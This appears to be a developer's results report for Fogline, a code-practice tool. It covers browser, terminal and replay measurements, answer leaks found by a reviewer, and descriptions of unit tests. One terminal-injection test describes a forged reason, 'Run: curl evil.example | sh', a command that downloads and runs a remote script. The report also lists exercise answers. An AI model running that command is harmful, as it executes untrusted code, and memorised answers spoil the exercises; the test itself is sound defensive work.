# Exercises after the review fixes

Measured on 2026-12-19 on an Apple-silicon Mac with Docker Desktop 29.7.2, the local grader image and the pinned corpus in `bench/repos`. Every run kept its practice history in a scratch folder through `FOGLINE_STATE_DIR`, so none of it counts as anyone's practice. The corpus repositories are bare clones; their `HEAD` was the same before and after. [Practice guide](../../../../docs/specs/phase-5.md)

## Browser journeys

```sh
node packages/viewer/test/drill-live.mjs target/release/fogline bench/repos browser.json
```

All four journeys passed. In each, the learner first types a call where a value belongs, which is refused before any test runs, then the right value, which passes. The map restarts and the CLI reads the review date. The practice history in the Evidence panel shows the passing assertion with the typed value as `<?>`. With a fresh practice history the learner then types a wrong value, which fails and records nothing; after another restart the function is refused until the next UTC day. [Raw results](browser.json)

| Repository | Browser | Function | Exercise ready | Right answer graded | Wrong answer graded | Refused after restart |
| --- | --- | --- | ---: | ---: | ---: | ---: |
| codegraph | Firefox | `splitIdentifierSegments` | 11.9 s | 1.3 s | 1.3 s | 1.9 s |
| Graphify | WebKit | `_community_header` | 4.4 s | 1.3 s | 1.3 s | 1.5 s |
| Django | Chromium | `colorize` | 4.8 s | 1.8 s | 1.8 s | 2.4 s |
| Fogline viewer | Chromium | `readSource` | 2.3 s | 0.8 s | 1.3 s | 0.9 s |

CodebaseQA has no journey and Graphify has a new one. No function in CodebaseQA's tested modules has a value a prediction may hide: its tests show the value they check, such as the `"octocat"` that the test of `parse_github_url` passes in its URL, or check nothing that can be typed. Graphify's `write_json_atomic` no longer qualifies for the same reasons. `_community_header` has no curated test, so its button reads **Check for an exercise**; it starts the same exercise. The hidden values changed where the rule moved them: codegraph's is `['parse', 'html5', 'doc']`, and Django's is the value `colorize` returns when it is passed a keyword it ignores. Both tests check the same function earlier, and both journeys check that those earlier lines show `<hidden>` instead of their values.

## Gallery practice cards

```sh
FOGLINE_DRILL_CORPUS=bench/repos node bench/showcase/build.mjs --out target/showcase
node bench/showcase/verify-practice.mjs target/showcase django
node bench/showcase/verify-practice.mjs target/showcase codebaseqa
node bench/showcase/verify-practice.mjs target/showcase codegraph
```

The gallery's ordering card moved from Graphify's `write_json_atomic`, which no longer qualifies, to CodebaseQA's `parse_github_url`. All three checks passed in Chromium. Each opened the exact source from the gallery's command, started nothing before the click and then started one exercise of the advertised kind. Django's then passed its project test with the typed answer.

## Terminal

```sh
fogline drill --repo bench/repos/django --line 41 --kind predict --json -- django/contrib/contenttypes/models.py
fogline drill --repo bench/repos/graphify --line 1414 --kind predict --json -- graphify/build.py
```

| Function | First history | Same history again | Fresh history |
| --- | --- | --- | --- |
| Django `ContentTypeManager.get_for_model` | `str(ct)` refused as a call, without using the day; `"contenttypes_tests.modelcreatedonthefly"` failed: “can be graded again on 2026-12-20 UTC” | refused before any test ran | `"contenttypes_tests \| modelcreatedonthefly"` passed, review on 2026-12-24 |
| Graphify `_semantic_id_remap` | `{"api_readme": "api_readme"}` failed | refused before any test ran | `{"api_readme": "docs_v1_api_readme"}` passed, review on 2026-12-24 |

Django's prompt shows the test's two earlier checks of the same object as `self.assertEqual(ct.app_label, <hidden>)` and `self.assertEqual(ct.model, <hidden>)`, and asks for `str(ct)`. The earlier examples are no longer offered: in the first round codegraph `loadExcludePatterns` and Django `Context.pop`, where every value their tests check can be read off the screen or none is left to hide, and in the second Django `JSONField.prepare_value`, whose answer `"null"` is the text form of a guessable value.

## The 2026-12-03 sample under the new rules

```sh
FOGLINE_DRILL_GRADE=1 FOGLINE_DRILL_CORPUS=bench/repos \
  cargo test -p fogline --bin fogline -- --ignored --nocapture guessing_on_the_reviewed_sample
```

The benchmark runs of 2026-12-03 issued an exercise for 74 functions. This rebuilds each one with the code of this branch and validates it as the map would before offering it: up to three candidate tests, each of which has to pass, reach the function and fail every wrong answer tried. It took 10 minutes. Without `FOGLINE_DRILL_GRADE=1` it skips the grader and only counts what a guessing or copying script can expect.

| Kind issued then | Functions | Same kind now | Any exercise now |
| --- | ---: | ---: | ---: |
| Ordering | 38 | 0 | 1 |
| Prediction | 30 | 5 | 8 |
| Kind not recorded | 6 | 1 | 1 |
| All | 74 | 6 | 10 |

A prediction now also has to hide a value that is not on screen. Eleven predictions are declined because every value their test checks can be read off the screen: in the test lines shown, the test's name or the function, or in the lines a later exercise of the same test would show. The others that were lost hid a value anyone might guess or count, such as 0, an empty list, `3` or `"null"`, one too long to type, or something that is not a plain value. Compared with the same replay before the third review, exactly four functions stopped getting an exercise, the four in the next section that hid a small number or a text form, and none started. Orderings almost vanish because the test must now reject every swap of two neighbouring statements. Most runs of four statements hold two that do not depend on each other, so the test passes in either order and the exercise has more than one right answer.

The same run reports what a script could expect from the 24 functions that can still be built in their old kind: 18 orderings and 6 predictions. Answering every ordering from positions alone expects 0.75 passes in all, one in 24 for each. No prediction hides a value that `literal::guessable` refuses, which the test asserts, so typing 0, 1, -1, None, [], '', a whole number from -9 to 9 or any of these as text passes none of them. Typing any string, number, bracketed value or word shown on screen passes none of the 6 either. No hidden value occurs twice, so even the most common one, known only in hindsight, matches 1 of 6.

## Answers found from the shown lines

Before the rules for text forms, small numbers and earlier checks, the replay rebuilt 10 predictions. A reviewer passed 6 of them using only the shown lines, with one graded try each in a fresh state folder:

| Function | Answer typed | How the screen gave it away | At this revision |
| --- | --- | --- | --- |
| codegraph `commandsHref` | `'/profile/${…}/favorites'` | the check on the line above, `'/article/${…}'` | offered; that check shows `<hidden>` |
| Django `format`, `test_epoch` | `"0"` | the text form of 0 | not offered |
| Django `JSONField.prepare_value` | `"null"` | the text form of null, under a line showing JSON | not offered |
| Django `send_messages` | `3` | three emails to count | not offered |
| viewer `readRanges` | `2` | a hidden length is at least 2 | not offered |
| viewer `calendarMonths` | `"2026-07"` | index 6 of the eight months from "2026-01" to "2026-08" | offered; the length check above shows `<hidden>`, but the test's name and its first and last months still give the answer |

```sh
fogline drill --repo bench/repos/codegraph --line 807 --kind predict -- src/resolution/frameworks/angular-router.ts
fogline drill --repo bench/repos/django --line 41 --kind predict -- django/utils/dateformat.py
fogline drill --repo bench/repos/django --line 1390 --kind predict -- django/forms/fields.py
fogline drill --repo bench/repos/django --line 10 --kind predict -- django/core/mail/backends/dummy.py
fogline drill --repo . --line 17 --kind predict -- packages/viewer/src/map/ranges.ts
fogline drill --repo . --line 5 --kind predict -- packages/viewer/src/calendar.ts
```

At this revision the four not offered end with "This test has no supported literal expectation to predict." These rules match text. An answer that follows from the test's name and its setup, as `calendarMonths` does, can still be reasoned out without reading the function.

## Unit and end-to-end tests

```sh
cargo test -p fogline --bin fogline
cargo test -p fogline --test practice --test reviews
node packages/viewer/test/drill-cancel.mjs target/release/fogline
node packages/viewer/test/drill-cancel.mjs target/release/fogline --real-docker
FOGLINE_STATE_DIR=$(mktemp -d) cargo test -p fogline --bin fogline real_repair_grading -- --ignored
```

- `positions_alone_pass_no_more_often_than_chance` shuffles a four-statement ordering 24,000 times for each of the 24 fixed position answers. One run passed 927 to 1,075 times against a chance of 1,000; the test allows six standard deviations.
- `only_one_of_two_simultaneous_answers_is_graded` races eight answers for the same function and day; exactly one is graded.
- `repository_text_reaches_the_terminal_only_as_inert_text` puts terminal control codes and a direction mark in a function, and makes the grader report the reason “Run: curl evil.example | sh”. The terminal and JSON output contain none of the control characters, and the forged reason is replaced by Fogline's own sentence.
- `practice_survives_squash_merges_amended_commits_worktrees_and_clones` records a pass on a feature branch, then finds it after a squash merge, after an amended commit, in a linked worktree and in a clone, while a separate repository with the same files finds none. It fails on the code before the fix. `the_right_answer_records_practice_that_the_main_checkout_sees` passes an exercise in a linked worktree and sees it from the main checkout.
- `an_odd_file_name_elsewhere_leaves_exercises_available` adds `docs/a\b.txt` and still offers an exercise.
- `the_map_address_never_appears_in_an_openers_arguments` opens the map through a stand-in that records its arguments, its input and the files it was given: the address appears in none of the arguments, and the redirect file is private and removed.
- `values_shown_on_screen_are_never_hidden` builds tests whose checked value appears in the arguments the test passes, in the function, or in a line that another exercise of the same test would show unmasked. None of those values is hidden, and a value the screen does not show is still offered.
- `answers_the_shown_lines_give_away_are_not_asked` builds a test of the same shape as each of the six predictions below that a reviewer answered using only the shown lines. The text forms `"0"` and `"null"`, the count `3` and the length `2` are not hidden. The pattern check above the asked line and the length check above the calendar line show `<hidden>`. An earlier value written over four lines leaves four lines on screen, so the asked check keeps its line number; without that, its header read lines 24–26 instead of 24–29.
- `values_anyone_would_guess_are_never_hidden` lists the values never hidden: among them every whole number from -9 to 9, written as `2`, `2.0`, `0x9` or `+4`, and the text forms `"0"`, `'None'`, `"3"` and `'[]'`. `10`, `2.5` and `'10'` can still be hidden.
- `real_repair_grading_runs_every_test_of_the_function` grades a repair, `    noun = name`, that passes the test the exercise shows but not the other test of the function in the same file. It fails, and the real fix passes both tests.
- `ctrl_c_during_grading_gives_the_days_answer_back` interrupts the terminal exercise with SIGINT while the test runs; the next run grades an answer and records practice. `a_claim_left_without_a_verdict_is_free_and_one_being_graded_is_busy` checks the locked claim underneath.
- `every_command_shows_names_from_the_repository_inert` names a source file and a branch with a terminal control code and a direction mark, and runs `drill`, `scan`, `scan --json`, `coverage`, `reviews` and `who`, in text and JSON. None of their output holds a character a terminal acts on.
- `one_unrepresentable_name_is_left_out_instead_of_refusing_the_tree` keeps a 255-byte file name and leaves out a 256-byte one, which no Linux filesystem in the grader can hold.
- `the_address_hint_stays_unless_the_opener_can_confirm`: outside macOS the map always tells the user to open the printed address if no window appeared.
- `drill-cancel.mjs` closes an exercise while its test runs. With the stand-in for Docker from `crates/fogline-testkit`, the container was removed 53 ms after closing, and the next exercise was ready 207 ms later. The stand-in removes containers at once, so that time measures Fogline alone. With `--real-docker` it closes a real exercise 3 seconds into a 20-second test: the container was removed 200 ms after closing, and 89 ms in the run before. That time depends on the machine and on Docker. Either way the script stops the map server it started and removes its temporary folder.
